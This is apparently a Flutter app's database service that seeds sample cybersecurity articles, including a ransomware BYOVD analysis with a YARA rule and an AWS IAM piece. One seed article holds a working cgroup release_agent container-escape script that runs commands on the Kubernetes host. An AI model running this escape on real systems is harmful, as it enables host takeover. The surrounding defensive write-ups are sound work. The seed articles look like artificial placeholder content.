import 'package:flutter/foundation.dart';
import 'package:hive_flutter/hive_flutter.dart';
import '../models/article.dart';

class NoSqlDatabaseService {
  static const String boxName = 'cyber_articles_box';
  Box? _box;

  Future<void> init() async {
    if (!Hive.isBoxOpen(boxName)) {
      _box = await Hive.openBox(boxName);
    } else {
      _box = Hive.box(boxName);
    }

    if (_box!.isEmpty) {
      await seedInitialCyberArticles();
    }
  }

  Box get box {
    if (_box == null || !_box!.isOpen) {
      _box = Hive.box(boxName);
    }
    return _box!;
  }

  Future<List<Article>> getAllArticles() async {
    final values = box.values;
    final List<Article> list = [];
    for (var val in values) {
      if (val is Map) {
        list.add(Article.fromMap(val));
      }
    }
    // Sort latest first (or by ID)
    return list.reversed.toList();
  }

  Future<void> saveArticle(Article article) async {
    await box.put(article.id, article.toMap());
  }

  Future<void> updateArticle(Article article) async {
    await box.put(article.id, article.toMap());
  }

  Future<void> deleteArticle(String id) async {
    await box.delete(id);
  }

  Future<void> togglePublishStatus(String id) async {
    final raw = box.get(id);
    if (raw is Map) {
      final article = Article.fromMap(raw);
      final updated = article.copyWith(isPublished: !article.isPublished);
      await box.put(id, updated.toMap());
    }
  }

  Future<void> incrementLikes(String id) async {
    final raw = box.get(id);
    if (raw is Map) {
      final article = Article.fromMap(raw);
      final updated = article.copyWith(likes: article.likes + 1);
      await box.put(id, updated.toMap());
    }
  }

  Future<void> seedInitialCyberArticles() async {
    const initialPosts = [
      Article(
        id: 'cyber-001',
        title: 'Dissecting DarkBeam Ransomware: Kernel-Level EDR Evasion & Zero-Day Driver Exploitation',
        description:
            'Our threat intelligence unit observed a new sophisticated ransomware family abusing Bring-Your-Own-Vulnerable-Driver (BYOVD) tactics to terminate modern EDR hooks from ring 0.',
        content: '''### Executive Summary
In recent targeted intrusions across critical infrastructure entities, researchers identified **DarkBeam**, a next-generation ransomware strand employing signed third-party Windows kernel drivers to bypass state-of-the-art Endpoint Detection & Response (EDR) solutions.

### Technical Analysis: BYOVD Mechanism
The adversary deploys an authenticated, vulnerable driver (`asmmap64.sys`) signed by a compromised certificate authority. Through an exposed IOCTL handler `0x222008`, arbitrary kernel write primitives are achieved:

```c
// Decompiled IOCTL Dispatch Routine
NTSTATUS DispatchIoctl(PDEVICE_OBJECT DeviceObject, PIRP Irp) {
    PIO_STACK_LOCATION stack = IoGetCurrentIrpStackLocation(Irp);
    ULONG controlCode = stack->Parameters.DeviceIoControl.IoControlCode;
    if (controlCode == 0x222008) {
        // Arbitrary physical memory mapping without validation
        PVOID mapped = MapPhysicalMemory(stack->Parameters.DeviceIoControl.Type3InputBuffer);
        return STATUS_SUCCESS;
    }
    return STATUS_INVALID_DEVICE_REQUEST;
}
```

### MITRE ATT&CK Mapping
- **T1068**: Exploitation for Privilege Escalation
- **T1562.001**: Impair Defenses: Disable or Modify Tools
- **T1486**: Data Encrypted for Impact

### Detection & Yara Rule
```yara
rule DarkBeam_BYOVD_Loader {
    meta:
        description = "Detects DarkBeam kernel hook unloader"
        author = "CyberSec Threat Intelligence"
        severity = "Critical"
    strings:
        \$driver_name = "asmmap64.sys" wide ascii
        \$ioctl_code = { 08 20 22 00 }
        \$payload_marker = "DARKBEAM_V2_ENCRYPT_STREAM"
    condition:
        uint16(0) == 0x5A4D and 2 of them
}
```

### Mitigations & Remediation
1. Enforce **Microsoft Vulnerable Driver Blocklist** via Hypervisor-Protected Code Integrity (HVCI).
2. Restrict non-administrator kernel driver loading policies via Application Control (WDAC).
3. Review firewall egress for C2 beacons matching AS-level anomalies.''',
        image: 'assets/images/0.png',
        category: 'Threat Intel',
        date: '26 Sep 2026',
        author: 'Alex Mercer (Lead Threat Analyst)',
        readTime: '6 min read',
        isLinkOnly: false,
        isPublished: true,
        tags: ['Ransomware', 'BYOVD', 'Kernel Exploit', 'EDR Evasion'],
        likes: 42,
        cveId: 'CVE-2026-1940',
        severity: 'Critical',
      ),
      Article(
        id: 'cyber-002',
        title: 'CISA Emergency Directive 26-03: Mitigating Auth Bypass in Edge VPN Gateways',
        description:
            'Critical pre-authentication remote code execution vulnerability impacting global enterprise VPN appliances. Immediate patching and active IOC scanning mandated by CISA.',
        content: '',
        image: 'assets/images/1.png',
        category: 'Vulnerabilities',
        date: '25 Sep 2026',
        author: 'Cyber Dispatch Desk',
        readTime: '3 min read',
        isLinkOnly: true,
        sourceUrl: 'https://www.cisa.gov/news-events/cybersecurity-advisories',
        sourceDomain: 'cisa.gov',
        isPublished: true,
        tags: ['CISA', 'VPN Gateway', 'Auth Bypass', 'Remote Code Execution'],
        likes: 29,
        cveId: 'CVE-2026-3108',
        severity: 'Critical',
      ),
      Article(
        id: 'cyber-003',
        title: 'Securing Cloud Identities: Mitigating Privilege Escalation via AWS IAM AssumeRole Chains',
        description:
            'Step-by-step offensive and defensive analysis of cross-account IAM role trust policies, permission boundary bypasses, and continuous posture enforcement.',
        content: '''### Introduction
Cross-account privilege escalation remains the primary vector for post-compromise lateral movement in modern AWS enterprise multi-account architectures.

### The Attack Vector: Misconfigured `AssumeRole`
When trust policies specify wildcard principals or broad service conditions, attackers with low-privilege workload credentials can pivot across VPC boundaries:

```json
{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Effect": "Allow",
      "Principal": { "AWS": "arn:aws:iam::111222333444:root" },
      "Action": "sts:AssumeRole",
      "Condition": {
        "StringEquals": { "sts:ExternalId": "production-sync" }
      }
    }
  ]
}
```

### Defensive Guardrails: SCPs and Permission Boundaries
To permanently neutralize transitive role assumption vulnerabilities:
1. Attach Service Control Policies (SCPs) preventing `iam:PassRole` without explicit tag boundaries.
2. Enable AWS CloudTrail Insights anomaly detection for spike in `sts:AssumeRole` calls from ephemeral IP ranges.
3. Enforce IAM Access Analyzer findings in CI/CD pipeline triggers.''',
        image: 'assets/images/2.png',
        category: 'Cloud Security',
        date: '22 Sep 2026',
        author: 'Sarah Chen (Cloud Security Architect)',
        readTime: '8 min read',
        isLinkOnly: false,
        isPublished: true,
        tags: ['AWS', 'IAM', 'Cloud Security', 'Least Privilege'],
        likes: 19,
        severity: 'High',
      ),
      Article(
        id: 'cyber-004',
        title: 'BleepingComputer: North Korean Threat Actors Deploy Stealthy Rust-Based Backdoor',
        description:
            'A newly identified Lazarus subgroup targeted software supply chain maintainers using trojanized NPM and PyPI packages carrying cross-platform Rust payloads.',
        content: '',
        image: 'assets/images/recent_1.png',
        category: 'Threat Intel',
        date: '20 Sep 2026',
        author: 'News Feed Synergies',
        readTime: '4 min read',
        isLinkOnly: true,
        sourceUrl: 'https://www.bleepingcomputer.com/news/security/',
        sourceDomain: 'bleepingcomputer.com',
        isPublished: true,
        tags: ['APT', 'Supply Chain', 'Rust', 'Malware'],
        likes: 35,
        severity: 'High',
      ),
      Article(
        id: 'cyber-005',
        title: 'Red Teaming Modern Kubernetes: From Container Breakout to Cluster Takeover',
        description:
            'Comprehensive breakdown of offensive Kubernetes audit techniques: abused node mounts, hostPID exploitation, service account token theft, and admission webhook backdoors.',
        content: '''### Tactical Breakdown: Container Breakout
When containers run with excessive capabilities such as `CAP_SYS_ADMIN` or shared host namespaces, privilege escalation to the physical worker node is trivial.

### Abuse of `SYS_ADMIN` and `cgroup` v1
```bash
# Verify capabilities
capsh --print | grep sys_admin

# Exploit cgroup release_agent
mkdir /tmp/cgrp && mount -t cgroup -o memory cgroup /tmp/cgrp
mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
host_path=\$(sed -n 's/.*\\perdir=\\([^,]*\\).*/\\1/p' /etc/mtab)
echo "\$host_path/cmd" > /tmp/cgrp/release_agent
echo '#!/bin/sh' > /cmd
echo 'ps aux > /tmp/host_processes.txt' >> /cmd
chmod a+x /cmd
sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs"
```

### Hardening Guidelines
- Enforce Kubernetes **Pod Security Admission (PSA)** at `restricted` profile.
- Disable auto-mounting of default ServiceAccount tokens (`automountServiceAccountToken: false`).
- Deploy eBPF-powered runtime visibility tools like Falco or Tetragon.''',
        image: 'assets/images/recent_2.png',
        category: 'Zero-Day Research',
        date: '18 Sep 2026',
        author: 'Dmitri Voronov (Red Team Operator)',
        readTime: '10 min read',
        isLinkOnly: false,
        isPublished: true,
        tags: ['Kubernetes', 'Container Security', 'Red Team', 'eBPF'],
        likes: 54,
        severity: 'High',
      ),
    ];

    for (final post in initialPosts) {
      await box.put(post.id, post.toMap());
    }
    if (kDebugMode) {
      print('Seeded ${initialPosts.length} cybersecurity articles into NoSQL database');
    }
  }
}
